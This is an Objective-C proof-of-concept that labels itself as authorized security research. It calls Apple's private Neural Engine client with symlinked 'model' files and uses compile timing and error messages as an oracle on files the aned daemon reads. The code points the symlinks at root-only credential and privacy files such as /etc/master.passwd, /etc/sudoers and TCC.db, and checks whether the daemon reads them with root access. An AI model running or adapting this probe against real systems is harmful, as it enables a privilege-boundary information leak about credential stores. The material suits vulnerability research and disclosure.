// ane_timing_oracle.m — ANE aned file-size timing oracle
// Authorized security research on MacBook Neo (A18 Pro)
// Measures compile time as a function of symlink target file size
// Phase 12.1

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <dlfcn.h>
#include <stdio.h>
#include <sys/time.h>
#include <sys/stat.h>
#include <mach/mach_time.h>

static uint64_t now_ns(void) {
    static mach_timebase_info_data_t info = {0};
    if (info.denom == 0) mach_timebase_info(&info);
    return mach_absolute_time() * info.numer / info.denom;
}

static id g_modelClass = nil;
static id g_client = nil;

static id make_model(NSString *path, NSString *key) {
    NSURL *url = [NSURL fileURLWithPath:path];
    SEL sel = NSSelectorFromString(@"modelAtURL:key:");
    NSMethodSignature *sig = [g_modelClass methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:g_modelClass];
    [inv setSelector:sel];
    [inv setArgument:&url atIndex:2];
    [inv setArgument:&key atIndex:3];
    [inv invoke];
    id __unsafe_unretained result = nil;
    [inv getReturnValue:&result];
    return result;
}

typedef struct {
    BOOL success;
    uint64_t time_ns;
    NSString *fullError;
} Result;

static Result do_compile(id model) {
    Result r = {NO, 0, nil};
    SEL sel = NSSelectorFromString(@"compileModel:options:qos:error:");
    NSMethodSignature *sig = [g_client methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:g_client];
    [inv setSelector:sel];
    [inv setArgument:&model atIndex:2];
    NSDictionary *opts = @{};
    [inv setArgument:&opts atIndex:3];
    unsigned int qos = 0;
    [inv setArgument:&qos atIndex:4];
    __autoreleasing NSError *err = nil;
    [inv setArgument:&err atIndex:5];

    uint64_t t0 = now_ns();
    @try {
        [inv invoke];
    } @catch (NSException *e) {
        r.time_ns = now_ns() - t0;
        r.fullError = [e description];
        return r;
    }
    r.time_ns = now_ns() - t0;
    [inv getReturnValue:&r.success];

    if (err) {
        NSMutableString *errStr = [NSMutableString string];
        [errStr appendFormat:@"domain=%@ code=%ld", [err domain], (long)[err code]];
        if ([err localizedDescription])
            [errStr appendFormat:@" desc=\"%@\"", [err localizedDescription]];
        if ([err localizedFailureReason])
            [errStr appendFormat:@" reason=\"%@\"", [err localizedFailureReason]];
        if ([err userInfo]) {
            for (NSString *k in [err userInfo]) {
                id v = [err userInfo][k];
                NSString *vs = [v description];
                if ([vs length] > 100) vs = [vs substringToIndex:100];
                [errStr appendFormat:@" %@=\"%@\"", k, vs];
            }
        }
        r.fullError = errStr;
    }
    return r;
}

static NSString *setup_symlink(NSString *name, NSString *target) {
    NSString *path = [NSString stringWithFormat:@"/tmp/ane_to_%@", name];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:path error:nil];
    [fm createDirectoryAtPath:path withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *netPath = [path stringByAppendingPathComponent:@"model.espresso.net"];
    [fm createSymbolicLinkAtPath:netPath withDestinationPath:target error:nil];
    NSDictionary *shapes = @{@"layer_shapes": @{@"input": @{@"k":@1,@"w":@1,@"h":@1,@"n":@1}}};
    [[NSJSONSerialization dataWithJSONObject:shapes options:0 error:nil]
        writeToFile:[path stringByAppendingPathComponent:@"model.espresso.shape"] atomically:YES];
    [[NSData data] writeToFile:[path stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];
    return path;
}

static void rm(NSString *path) {
    [[NSFileManager defaultManager] removeItemAtPath:path error:nil];
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("=== ANE Timing Oracle & Error Oracle ===\n");
        printf("Phase 12.1 — PID: %d, UID: %d\n\n", getpid(), getuid());

        void *fw = dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW);
        if (!fw) { printf("[FATAL] Cannot load framework\n"); return 1; }
        g_modelClass = NSClassFromString(@"_ANEModel");
        g_client = [NSClassFromString(@"_ANEClient") performSelector:NSSelectorFromString(@"sharedConnection")];
        if (!g_client) { printf("[FATAL] No client\n"); return 1; }

        // ============================================================
        // PART A: Known-size file timing calibration
        // ============================================================
        printf("=== PART A: Known-Size Timing Calibration ===\n");
        printf("%-30s %10s %10s %10s %10s %10s\n", "Target", "Size", "Med(us)", "Min(us)", "Max(us)", "N");
        {
            // Create known-size temp files
            size_t sizes[] = {0, 64, 256, 1024, 4096, 16384, 65536, 262144, 1048576, 4194304, 16777216};
            const char *names[] = {"0B","64B","256B","1KB","4KB","16KB","64KB","256KB","1MB","4MB","16MB"};
            int nSizes = sizeof(sizes) / sizeof(sizes[0]);

            for (int i = 0; i < nSizes; i++) {
                NSString *tmpFile = [NSString stringWithFormat:@"/tmp/ane_cal_%d", i];
                NSMutableData *data = [NSMutableData dataWithLength:sizes[i]];
                if (sizes[i] > 0) arc4random_buf([data mutableBytes], sizes[i]);
                [data writeToFile:tmpFile atomically:YES];

                NSString *mp = setup_symlink([NSString stringWithFormat:@"cal_%d", i], tmpFile);

                #define NRUNS 10
                uint64_t times[NRUNS];
                for (int j = 0; j < NRUNS; j++) {
                    NSString *key = [NSString stringWithFormat:@"cal_%d_%d_%llu", i, j, now_ns()];
                    id model = make_model(mp, key);
                    Result r = do_compile(model);
                    times[j] = r.time_ns;
                }

                // Sort
                for (int a = 0; a < NRUNS-1; a++)
                    for (int b = a+1; b < NRUNS; b++)
                        if (times[a] > times[b]) { uint64_t t=times[a]; times[a]=times[b]; times[b]=t; }

                printf("%-30s %10zu %10.0f %10.0f %10.0f %10d\n",
                       names[i],
                       sizes[i],
                       times[NRUNS/2]/1000.0,  // median
                       times[0]/1000.0,         // min
                       times[NRUNS-1]/1000.0,   // max
                       NRUNS);

                rm(mp);
                rm(tmpFile);
            }
        }

        // ============================================================
        // PART B: System file timing measurement (infer sizes)
        // ============================================================
        printf("\n=== PART B: System File Timing (Infer Sizes) ===\n");
        printf("%-50s %10s %10s %10s\n", "Target", "Med(us)", "StatSize", "Match?");
        {
            struct { const char *name; NSString *path; } targets[] = {
                {"passwd",              @"/etc/passwd"},
                {"hosts",               @"/etc/hosts"},
                {"resolv.conf",         @"/etc/resolv.conf"},
                {"sudoers",             @"/etc/sudoers"},
                {"master.passwd",       @"/etc/master.passwd"},
                {"shells",              @"/etc/shells"},
                {"fstab",               @"/etc/fstab"},
                {"ssh_config",          @"/etc/ssh/ssh_config"},
                {"sshd_config",         @"/etc/ssh/sshd_config"},
                {"kern.release.t8140",  @"/System/Library/Kernels/kernel.release.t8140"},
                {"SystemVersion.plist", @"/System/Library/CoreServices/SystemVersion.plist"},
                {"/usr/bin/id",         @"/usr/bin/id"},
                {"/usr/bin/login",      @"/usr/bin/login"},
                {"/usr/bin/su",         @"/usr/bin/su"},
                {"TCC.db",             @"/Library/Application Support/com.apple.TCC/TCC.db"},
                {"authorization.plist", @"/etc/authorization"},
                {"loginwindow.plist",   @"/Library/Preferences/com.apple.loginwindow.plist"},
                {"nonexistent",         @"/tmp/this_does_not_exist_xyz"},
            };
            int nTargets = sizeof(targets) / sizeof(targets[0]);

            for (int i = 0; i < nTargets; i++) {
                NSString *mp = setup_symlink([NSString stringWithFormat:@"sys_%d", i],
                                            targets[i].path);

                uint64_t times[5];
                for (int j = 0; j < 5; j++) {
                    NSString *key = [NSString stringWithFormat:@"sys_%d_%d_%llu", i, j, now_ns()];
                    id model = make_model(mp, key);
                    Result r = do_compile(model);
                    times[j] = r.time_ns;
                }
                for (int a = 0; a < 4; a++)
                    for (int b = a+1; b < 5; b++)
                        if (times[a] > times[b]) { uint64_t t=times[a]; times[a]=times[b]; times[b]=t; }

                // Try to stat the file ourselves for comparison
                struct stat st;
                NSString *sizeStr = @"?";
                if (stat([targets[i].path UTF8String], &st) == 0) {
                    sizeStr = [NSString stringWithFormat:@"%lld", (long long)st.st_size];
                } else {
                    sizeStr = @"ENOENT/EPERM";
                }

                printf("%-50s %10.0f %10s\n",
                       targets[i].name,
                       times[2]/1000.0,
                       [sizeStr UTF8String]);

                rm(mp);
            }
        }

        // ============================================================
        // PART C: Detailed error message capture
        // ============================================================
        printf("\n=== PART C: Error Message Analysis ===\n");
        {
            struct { const char *name; NSString *path; } errTargets[] = {
                {"passwd",      @"/etc/passwd"},
                {"empty",       @"/dev/null"},
                {"nonexist",    @"/tmp/nonexist_ane_xyz"},
                {"directory",   @"/etc"},
                {"binary",      @"/usr/bin/id"},
                {"plist_bin",   @"/System/Library/CoreServices/SystemVersion.plist"},
            };
            int n = sizeof(errTargets) / sizeof(errTargets[0]);

            for (int i = 0; i < n; i++) {
                NSString *mp = setup_symlink([NSString stringWithFormat:@"err_%d", i],
                                            errTargets[i].path);
                NSString *key = [NSString stringWithFormat:@"err_%d_%llu", i, now_ns()];
                id model = make_model(mp, key);
                Result r = do_compile(model);

                printf("  %-12s: success=%d time=%.0fus\n",
                       errTargets[i].name, r.success, r.time_ns/1000.0);
                if (r.fullError) {
                    printf("    error: %s\n",
                           [[r.fullError length] > 200 ?
                            [r.fullError substringToIndex:200] : r.fullError UTF8String]);
                } else {
                    printf("    error: (none)\n");
                }
                rm(mp);
            }
        }

        // ============================================================
        // PART D: loadModel timing (does it do more processing?)
        // ============================================================
        printf("\n=== PART D: loadModel Timing with Symlinks ===\n");
        {
            struct { const char *name; NSString *path; } loadTargets[] = {
                {"passwd",      @"/etc/passwd"},
                {"kernel",      @"/System/Library/Kernels/kernel.release.t8140"},
                {"empty",       @"/dev/null"},
                {"binary_id",   @"/usr/bin/id"},
            };
            int n = sizeof(loadTargets) / sizeof(loadTargets[0]);

            SEL loadSel = NSSelectorFromString(@"loadModel:options:qos:error:");

            for (int i = 0; i < n; i++) {
                NSString *mp = setup_symlink([NSString stringWithFormat:@"load_%d", i],
                                            loadTargets[i].path);
                NSString *key = [NSString stringWithFormat:@"load_%d_%llu", i, now_ns()];
                id model = make_model(mp, key);

                if (model && [g_client respondsToSelector:loadSel]) {
                    NSMethodSignature *sig = [g_client methodSignatureForSelector:loadSel];
                    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
                    [inv setTarget:g_client];
                    [inv setSelector:loadSel];
                    [inv setArgument:&model atIndex:2];
                    NSDictionary *opts = @{};
                    [inv setArgument:&opts atIndex:3];
                    unsigned int qos = 0;
                    [inv setArgument:&qos atIndex:4];
                    __autoreleasing NSError *err = nil;
                    [inv setArgument:&err atIndex:5];

                    uint64_t t0 = now_ns();
                    @try {
                        [inv invoke];
                    } @catch (NSException *e) {
                        printf("  %-12s: EXCEPTION (%.0fus) %s\n",
                               loadTargets[i].name,
                               (now_ns()-t0)/1000.0,
                               [[e description] UTF8String]);
                        rm(mp);
                        continue;
                    }
                    uint64_t elapsed = now_ns() - t0;

                    BOOL result = NO;
                    [inv getReturnValue:&result];

                    printf("  %-12s: %s %.0fus",
                           loadTargets[i].name,
                           result ? "OK" : "FAIL",
                           elapsed/1000.0);
                    if (err) {
                        printf(" err=\"%s\"",
                               [[err localizedDescription] length] > 80 ?
                               [[[err localizedDescription] substringToIndex:80] UTF8String] :
                               [[err localizedDescription] UTF8String]);
                    }
                    printf("\n");
                }
                rm(mp);
            }
        }

        // ============================================================
        // PART E: Weighted symlink test — can we observe aned reading
        //         /etc/master.passwd (sensitive, root-only readable)?
        // ============================================================
        printf("\n=== PART E: Root-Only File Access Test ===\n");
        {
            // Files that only root can read — timing confirms root-level access
            struct { const char *name; NSString *path; BOOL rootOnly; } rootTests[] = {
                {"passwd (anyone)",     @"/etc/passwd",         NO},
                {"master.passwd (root)",@"/etc/master.passwd",  YES},
                {"sudoers (root)",      @"/etc/sudoers",        YES},
                {"shadow dir",          @"/var/db/dslocal/nodes/Default/users/root.plist", YES},
                {"auth plist",          @"/etc/authorization",  NO},
            };
            int n = sizeof(rootTests) / sizeof(rootTests[0]);

            for (int i = 0; i < n; i++) {
                // First check if WE can read it
                BOOL weCanRead = [[NSFileManager defaultManager] isReadableFileAtPath:rootTests[i].path];

                NSString *mp = setup_symlink([NSString stringWithFormat:@"root_%d", i],
                                            rootTests[i].path);

                uint64_t times[5];
                for (int j = 0; j < 5; j++) {
                    NSString *key = [NSString stringWithFormat:@"root_%d_%d_%llu", i, j, now_ns()];
                    id model = make_model(mp, key);
                    Result r = do_compile(model);
                    times[j] = r.time_ns;
                }
                for (int a = 0; a < 4; a++)
                    for (int b = a+1; b < 5; b++)
                        if (times[a] > times[b]) { uint64_t t=times[a]; times[a]=times[b]; times[b]=t; }

                struct stat st;
                long long fsize = -1;
                if (stat([rootTests[i].path UTF8String], &st) == 0) fsize = st.st_size;

                printf("  %-30s readable_by_us=%s size=%lld median=%.0fus\n",
                       rootTests[i].name,
                       weCanRead ? "YES" : "NO",
                       fsize,
                       times[2]/1000.0);

                rm(mp);
            }
        }

        printf("\n=== Timing oracle probe complete ===\n");
    }
    return 0;
}
